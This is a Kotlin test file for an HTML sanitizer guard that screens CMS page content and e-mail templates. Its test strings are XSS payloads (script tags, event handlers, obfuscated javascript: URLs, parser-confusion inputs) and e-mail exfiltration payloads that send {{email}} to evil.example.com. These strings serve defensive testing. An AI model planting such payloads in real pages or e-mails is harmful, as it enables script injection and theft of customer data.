package org.xbery.artbeams.mcp.server

import io.kotest.assertions.throwables.shouldNotThrowAny
import io.kotest.assertions.throwables.shouldThrow
import io.kotest.assertions.withClue
import io.kotest.core.spec.style.StringSpec

class ActiveContentGuardTest :
    StringSpec({
        val guard = ActiveContentGuard()

        fun shouldRefuse(vararg texts: String) = texts.forEach {
            withClue(it) { shouldThrow<ToolInputException> { guard.requireNoNewActiveContent("", it) } }
        }

        "ordinary HTML of an editor is allowed" {
            listOf(
                "<h2>Nadpis</h2><p class=\"lead\" style=\"color: red\">Text <a href=\"https://example.com/?a=1&b=2\">odkaz</a></p>",
                "<img src=\"/media/a.jpg\" alt=\"x\"><table><tr><td>1</td></tr></table>",
                "1 < 2 and online=yes, javascript is a language",
                "<img src=\"data:image/png;base64,iVBORw0KGgo=\">"
            ).forEach { withClue(it) { shouldNotThrowAny { guard.requireNoNewActiveContent("", it) } } }
        }

        "scripts in all forms are refused" {
            shouldRefuse(
                "<script>alert(1)</script>",
                "<ScRiPt src=//evil.example.com>",
                "<img src=x onerror=alert(1)>",
                "<img src=x\nonerror\n=alert(1)>",
                "<svg/onload=alert(1)>",
                "<math><mi xlink:href=\"data:x\"></math>",
                "<iframe srcdoc=\"&lt;script&gt;\"></iframe>",
                "<a href=\"javascript:alert(1)\">x</a>",
                "<a href=\"java&#10;script:alert(1)\">x</a>",
                "<a href=\"&#x6A;avascript&colon;alert(1)\">x</a>",
                "<a href=\"\u0001javascript:alert(1)\">x</a>",
                "<a href=\"data:text/html,<script>\">x</a>",
                "<form action=/admin/users><button>x</button></form>",
                "<base href=//evil.example.com>",
                "<meta http-equiv=refresh content=0>",
                "<style>*{background:url(//evil.example.com)}</style>",
                "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
                "<template><img src=x onerror=alert(1)></template>",
                "<table><script>alert(1)</script></table>"
            )
        }

        "only new active content is refused" {
            val current = "<p>a</p><script>own()</script>"
            shouldNotThrowAny { guard.requireNoNewActiveContent(current, "<p>b</p><script>own()</script>") }
            shouldThrow<ToolInputException> { guard.requireNoNewActiveContent(current, "$current<script>own()</script>") }
            shouldThrow<ToolInputException> { guard.requireNoNewActiveContent(current, "<script>other()</script>") }
        }

        "content that the parser reads in another way than a browser is refused" {
            shouldRefuse(
                "<img src=x ${(0..519).joinToString(" ") { "a$it" }} onerror=alert(1)>",
                "text<body onload=alert(1)>",
                "<HTML onclick=alert(1)>",
                "<p>x</p><!-- the rest of the page",
                "<img alt=\"the rest of the page",
                "<b>".repeat(4000) + "x",
                (0..39).joinToString("") { "<b a$it>" } + "<p>x".repeat(16_000)
            )
        }

        "a page with many nested forbidden elements needs little memory" {
            shouldRefuse("<svg>".repeat(150) + "x".repeat(190_000), "<svg></svg>".repeat(17_000))
        }

        "an e-mail can be a whole document with styles but without scripts" {
            val email = "<!DOCTYPE html><html><head><title>T</title><style>p{color:red}</style></head><body style=\"margin:0\">" +
                "<img src=\"{{webUrl}}/media/logo.png\"><p>{{#name}}Dear {{name}}{{/name}}</p><a href=\"{{memberLoginUrl}}\">Log in</a></body></html>"
            shouldNotThrowAny { guard.requireSafeEmail("", email) }
            listOf("<style></style><script></script>", "<html><body onload=\"alert(1)\">x</body></html>").forEach {
                withClue(it) { shouldThrow<ToolInputException> { guard.requireSafeEmail("", it) } }
            }
        }

        "data of a customer in an e-mail cannot be sent to another website" {
            listOf(
                "<img src=\"https://evil.example.com/?u={{email}}\">",
                "<a href=\"https://evil.example.com/?u={{email}}\">x</a>",
                "<a href=\"{{webUrl}}/../?{{email}}\">x</a>",
                "<p style=\"background:url(//evil.example.com/{{email}})\">x</p>",
                "<style>p{background:url(//evil.example.com/{{email}})}</style>",
                "<!--[if mso]><img src=\"//evil.example.com/{{email}}\"><![endif]-->",
                "<img alt=\"{{#email}}\" src=\"//evil.example.com\">",
                "<img src='//evil.example.com/?{{email}}",
                "<{{#webName}}{{/webName}}img src=\"//evil.example.com/{{email}}\">",
                "<{{senderAddress}}img src=\"//evil.example.com/{{email}}\">",
                "<title></ti{{#webName}}{{/webName}}tle><img src=\"//evil.example.com/{{email}}\"></title>",
                "{{#a}}<title>{{/a}}<img src=\"//evil.example.com/{{email}}\">{{#a}}</title>{{/a}}",
                "{{token{{#webName}}{{/webName}}Url}}"
            ).forEach { withClue(it) { shouldThrow<ToolInputException> { guard.requireSafeEmail("", it) } } }
            val current = "<a href=\"https://example.com/?u={{email}}\">x</a>"
            shouldNotThrowAny { guard.requireSafeEmail(current, "<h1>New</h1>$current") }
        }
    })
